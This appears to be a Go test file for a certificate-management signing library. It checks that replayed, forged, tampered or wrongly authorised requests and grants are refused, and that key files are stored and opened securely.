	addReq("replayed six minutes later", "POST", jobPath, "", body, goodH, testNow.Add(6*time.Minute), "request time")
	addReq("dated six minutes ahead", "POST", jobPath, "", body, signAs(helper, "POST", jobPath, "", body, testNow.Add(6*time.Minute)), testNow, "request time")
	addReq("signed by another key", "POST", jobPath, "", body, signAs(attacker, "POST", jobPath, "", body, testNow), testNow, "different key")
	claimedReq := signAs(attacker, "POST", jobPath, "", body, testNow)
	claimedReq.SignatureInput = strings.Replace(claimedReq.SignatureInput, KeyID(pubOf(attacker)), KeyID(pubOf(helper)), 1)
	addReq("another key claiming the device key id", "POST", jobPath, "", body, claimedReq, testNow, "signature does not match")
	noDigest := goodH
	noDigest.SignatureInput = strings.Replace(goodH.SignatureInput, ` "content-digest"`, "", 1)
	addReq("signature that does not cover the body", "POST", jobPath, "", body, noDigest, testNow, "signature input")
	noNonce := goodH
	noNonce.SignatureInput = strings.Replace(goodH.SignatureInput, `;nonce="`+nonce+`"`, "", 1)
	addReq("signature without a nonce", "POST", jobPath, "", body, noNonce, testNow, "signature input")
	otherTag := goodH
	otherTag.SignatureInput = strings.Replace(goodH.SignatureInput, "quarkshield-clm", "other-app", 1)
	addReq("signature made for another purpose", "POST", jobPath, "", body, otherTag, testNow, "signature input")
	later := goodH
	later.SignatureInput = strings.Replace(goodH.SignatureInput, "created=", "created=1", 1)
	addReq("time field with an extra digit", "POST", jobPath, "", body, later, testNow, "signature input")
	redated := goodH
	redated.SignatureInput = strings.Replace(goodH.SignatureInput, fmt.Sprintf("created=%d", testNow.Unix()), fmt.Sprintf("created=%d", testNow.Unix()+60), 1)
	addReq("time changed after signing", "POST", jobPath, "", body, redated, testNow, "signature does not match")
	addReq("path with a dot segment trick", "POST", "/api/clm/device/../admin", "", body, goodH, testNow, "signature does not match")
	addReq("path with a space", "POST", "/api/clm/device/jobs/job 01", "", body, goodH, testNow, "not in the accepted form")
	return v
}

func matches(err error, want string) bool {
	for _, part := range strings.Split(want, "|") {
		if strings.Contains(err.Error(), part) {
			return true
		}
	}
	return false
}

func TestVectors(t *testing.T) {
	v := buildVectors(t)
	out, err := json.MarshalIndent(v, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	out = append(out, '\n')
	path := filepath.Join("testdata", "vectors.json")
	if *update {
		if err := os.MkdirAll("testdata", 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, out, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	onDisk, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("%v (run: go test ./clm/ -update)", err)
	}
	if !bytes.Equal(onDisk, out) {
		t.Fatal("testdata/vectors.json is out of date (run: go test ./clm/ -update)")
	}

	// Run from the file, exactly as the server tests do.
	var file vectors
	if err := json.Unmarshal(onDisk, &file); err != nil {
		t.Fatal(err)
	}
	pub, err := ParsePublicKey(file.ApproverKey)
	if err != nil {
		t.Fatal(err)
	}
	now, _ := time.Parse("2006-01-02T15:04:05Z", file.Now)
	var grant *Grant
	for _, c := range file.Cases {
		// Every case travels as JSON, so the envelope parser is tested too.
		raw, _ := json.Marshal(c.Signed)
		var err error
		var timeErr error
		signed, perr := ParseSigned(raw)
		switch {
		case perr != nil:
			err = perr
		case c.Expect == "grant":
			var g *Grant
			if g, err = VerifyGrant(signed, pub); err == nil {
				timeErr = g.CheckTime(now)
				if c.Name == "good grant" {
					grant = g
				}
			}
		case c.Expect == "enrollment":
			_, err = VerifyEnrollment(signed, pub)
		case c.Expect == "revocation":
			var r *Revocation
			if r, err = VerifyRevocation(signed, pub); err == nil {
				timeErr = r.CheckTime(now)
			}
		case c.Expect == "emergency":
			var e *Emergency
			if e, err = VerifyEmergency(signed, pub); err == nil {
				timeErr = e.CheckTime(now)
			}
		case c.Expect == "approver_key":
			_, _, err = VerifyApproverKey(signed)
		default:
			t.Fatalf("%s: unknown expectation %q", c.Name, c.Expect)
		}
		switch {
		case c.Valid && err != nil:
			t.Errorf("%s: refused, but it is valid: %v", c.Name, err)
		case !c.Valid && err == nil:
			t.Errorf("%s: ACCEPTED, but it must be refused", c.Name)
		case !c.Valid && !matches(err, c.Error):
			t.Errorf("%s: refused for the wrong reason: %v (want %q)", c.Name, err, c.Error)
		case c.Valid && c.TimeError != "" && (timeErr == nil || !matches(timeErr, c.TimeError)):
			t.Errorf("%s: time check gave %v, want %q", c.Name, timeErr, c.TimeError)
		case c.Valid && c.TimeError == "" && timeErr != nil:
			t.Errorf("%s: time check refused it: %v", c.Name, timeErr)
		}
	}
	if grant == nil {
		t.Fatal("the good grant was not accepted")
	}
	for _, c := range file.Jobs {
		j, err := ParseJob([]byte(c.Job))
		var order *Emergency
		if err == nil && c.EmergencyOrder != nil {
			order, err = VerifyEmergency(*c.EmergencyOrder, pub)
		}
		if err == nil {
			err = CheckJobWithOrder(j, grant, order, now)
		}
		switch {
		case c.Valid && err != nil:
			t.Errorf("%s: refused, but it is valid: %v", c.Name, err)
		case !c.Valid && err == nil:
			t.Errorf("%s: ACCEPTED, but it must be refused", c.Name)
		case !c.Valid && !matches(err, c.Error):
			t.Errorf("%s: refused for the wrong reason: %v (want %q)", c.Name, err, c.Error)
		}
	}
	devicePub, err := ParsePublicKey(file.HelperPublicKey)
	if err != nil {
		t.Fatal(err)
	}
	if len(file.Requests) < 20 {
		t.Fatal("the request cases are missing")
	}
	for _, c := range file.Requests {
		at, _ := time.Parse("2006-01-02T15:04:05Z", c.Now)
		reqBody, _ := b64.DecodeString(c.Body)
		_, err := VerifyRequest(devicePub, c.Method, c.Path, c.Query, reqBody, c.Headers, at)
		switch {
		case c.Valid && err != nil:
			t.Errorf("%s: refused, but it is valid: %v", c.Name, err)
		case !c.Valid && err == nil:
			t.Errorf("%s: ACCEPTED, but it must be refused", c.Name)
		case !c.Valid && !matches(err, c.Error):
			t.Errorf("%s: refused for the wrong reason: %v (want %q)", c.Name, err, c.Error)
		}
	}
	for _, c := range file.Audit {
		_, err := VerifyAuditExport(c.Export)
		switch {
		case c.Valid && err != nil:
			t.Errorf("%s: refused, but it is valid: %v", c.Name, err)
		case !c.Valid && err == nil:
			t.Errorf("%s: ACCEPTED, but it must be refused", c.Name)
		case !c.Valid && !matches(err, c.Error):
			t.Errorf("%s: refused for the wrong reason: %v (want %q)", c.Name, err, c.Error)
		}
	}
}

func TestGrantRoundTripAndDevices(t *testing.T) {
	g, err := ParseGrant(must(t, goodGrant()))
	if err != nil {
		t.Fatal(err)
	}
	body, err := g.Body()
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(body, must(t, goodGrant())) {
		t.Fatal("Grant.Body does not reproduce the signed bytes")
	}
	hk, rk, ak := KeyID(pubOf(helper)), KeyID(pubOf(runner)), KeyID(pubOf(attacker))
	for _, c := range []struct {
		tenant, role, key string
		ok                bool
	}{
		{"examplecorp", "helper", hk, true},
		{"examplecorp", "runner", rk, true},
		{"examplecorp", "helper", rk, false}, // a runner key cannot act as the helper
		{"examplecorp", "runner", hk, false},
		{"examplecorp", "helper", ak, false},
		{"othercorp", "helper", hk, false},
		{"examplecorp", "admin", hk, false},
	} {
		if err := g.AuthorizesDevice(c.tenant, c.role, c.key); (err == nil) != c.ok {
			t.Errorf("AuthorizesDevice(%s, %s): got %v, want ok=%t", c.tenant, c.role, err, c.ok)
		}
	}
}

func TestJobForDevice(t *testing.T) {
	g, err := ParseGrant(must(t, goodGrant()))
	if err != nil {
		t.Fatal(err)
	}
	hk, rk := KeyID(pubOf(helper)), KeyID(pubOf(runner))
	job := func(step string) *Job {
		return &Job{JobID: "job_01", BindingID: g.BindingID, GrantID: g.GrantID, GrantVersion: g.Version, Kind: "certificate",
			Step: step, Trigger: "manual", LeaseExpiresAt: testNow.Add(10 * time.Minute)}
	}
	for _, c := range []struct {
		step, tenant, role, key string
		ok                      bool
	}{
		{"GENERATE_KEY_AND_CSR", "examplecorp", "helper", hk, true},
		{"DEPLOY", "examplecorp", "helper", hk, true},
		{"VERIFY", "examplecorp", "helper", hk, true},
		{"CLEANUP", "examplecorp", "helper", hk, true},
		{"ORDER", "examplecorp", "runner", rk, true},
		{"ORDER", "examplecorp", "helper", hk, false},                // a helper never talks to the CA
		{"GENERATE_KEY_AND_CSR", "examplecorp", "runner", rk, false}, // a runner never makes the key
		{"DEPLOY", "examplecorp", "runner", rk, false},
		{"DEPLOY", "othercorp", "helper", hk, false},
		{"DEPLOY", "examplecorp", "helper", rk, false},
		{"ROLLBACK", "examplecorp", "helper", hk, false},
	} {
		if err := CheckJobForDevice(job(c.step), g, nil, c.tenant, c.role, c.key, testNow); (err == nil) != c.ok {
			t.Errorf("CheckJobForDevice(%s as %s): got %v, want ok=%t", c.step, c.role, err, c.ok)
		}
	}
	for _, s := range JobSteps {
		if StepRole(s) == "" {
			t.Errorf("step %s has no role", s)
		}
	}
}

func TestGrantSuccession(t *testing.T) {
	at := func(version int, extra string) *Grant {
		m := goodGrant()
		m["version"] = version
		if extra != "" {
			m["names"] = []interface{}{"portal.example.com", extra}
		}
		g, err := ParseGrant(must(t, m))
		if err != nil {
			t.Fatal(err)
		}
		return g
	}
	v3 := at(3, "")
	last := &GrantRecord{Version: 3, BodySHA256: v3.BodySHA256}
	if err := v3.CheckSuccession(nil); err != nil {
		t.Errorf("first grant: %v", err)
	}
	if err := v3.CheckSuccession(last); err != nil {
		t.Errorf("same grant again: %v", err)
	}
	if err := at(4, "").CheckSuccession(last); err != nil {
		t.Errorf("newer grant: %v", err)
	}
	if err := at(2, "").CheckSuccession(last); err == nil {
		t.Error("an older grant was accepted after a newer one")
	}
	if err := at(3, "extra.example.com").CheckSuccession(last); err == nil {
		t.Error("a different grant with the same version was accepted")
	}
}

func TestNameCovers(t *testing.T) {
	for _, c := range []struct {
		granted, host string
		want          bool
	}{
		{"portal.example.com", "portal.example.com", true},
		{"*.example.com", "a.example.com", true},
		{"*.example.com", "example.com", false},
		{"*.example.com", "a.b.example.com", false},
		{"*.example.com", "aexample.com", false},
		{"portal.example.com", "evil-portal.example.com", false},
	} {
		if got := NameCovers(c.granted, c.host); got != c.want {
			t.Errorf("NameCovers(%q, %q) = %t", c.granted, c.host, got)
		}
	}
}

func TestDeviceKeyFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "device.key")
	pub, err := CreateDeviceKeyFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := CreateDeviceKeyFile(path); err == nil {
		t.Fatal("an existing device key was overwritten")
	}
	priv, err := OpenDeviceKeyFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(pubOf(priv), pub) {
		t.Fatal("the device key file opened to a different key")
	}
	if runtime.GOOS != "windows" {
		_ = os.Chmod(path, 0o644)
		if _, err := OpenDeviceKeyFile(path); err == nil {
			t.Fatal("a device key readable by other users was accepted")
		}
	}
	// Two requests never share a nonce.
	if NewNonce() == NewNonce() {
		t.Fatal("nonces repeat")
	}
}

func TestKeyFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "approver.key")
	if _, err := CreateKeyFile(path, "short"); err == nil {
		t.Fatal("a short passphrase was accepted")
	}
	pub, err := CreateKeyFile(path, "correct horse battery")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := CreateKeyFile(path, "correct horse battery"); err == nil {
		t.Fatal("an existing key file was overwritten")
	}
	info, _ := os.Stat(path)
	if info.Mode().Perm() != 0o600 {
		t.Errorf("key file mode is %v, want 0600", info.Mode().Perm())
	}
	raw, _ := os.ReadFile(path)
	if bytes.Contains(raw, []byte("seed")) || bytes.Contains(raw, []byte("private")) {
		t.Error("the key file names private material in clear text")
	}
	priv, err := OpenKeyFile(path, "correct horse battery")
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(pubOf(priv), pub) {
		t.Fatal("the key file opened to a different key")
	}
	if _, err := OpenKeyFile(path, "wrong horse battery"); err == nil {
		t.Fatal("a wrong passphrase opened the key file")
	}
	// Swapping the stated key id must not open the file.
	var kf map[string]interface{}
	_ = json.Unmarshal(raw, &kf)
	kf["key_id"] = KeyID(pubOf(attacker))
	swapped, _ := json.Marshal(kf)
	_ = os.WriteFile(path, swapped, 0o600)
	if _, err := OpenKeyFile(path, "correct horse battery"); err == nil {
		t.Fatal("a key file with an altered key id was opened")
	}
}

// A key file written before the cipher was changed to the form that draws its own
// nonce (the only one allowed in strict FIPS 140 mode) must still open: the layout of
// the file did not change. The file is a throwaway key made for this test.
func TestKeyFileWrittenByAnEarlierBuildStillOpens(t *testing.T) {
	const path, id = "testdata/approver_key_v1_test_only.json", "b240aed6441f7bfe389e6de9a53f5fb84c2a41db1e7d6b5a942cf9130bca5bca"
	priv, err := OpenKeyFile(path, "correct horse battery")
	if err != nil {
		t.Fatal(err)
	}
	if got := KeyID(priv.Public().(ed25519.PublicKey)); got != id {
		t.Fatalf("key id %s, want %s", got, id)
	}
	if _, err := OpenKeyFile(path, "correct horse battery!"); err == nil {
		t.Fatal("a wrong passphrase opened the file")
	}
}

func TestExternalBindingRefusesAShortKey(t *testing.T) {
	c := &ACMEClient{EAB: &EABKey{KeyID: "kid", MACKey: make([]byte, 13)}}
	if _, err := c.externalBinding(); err == nil || !strings.Contains(err.Error(), "112 bits") {
		t.Fatalf("a 13-byte key: %v", err)
	}
}
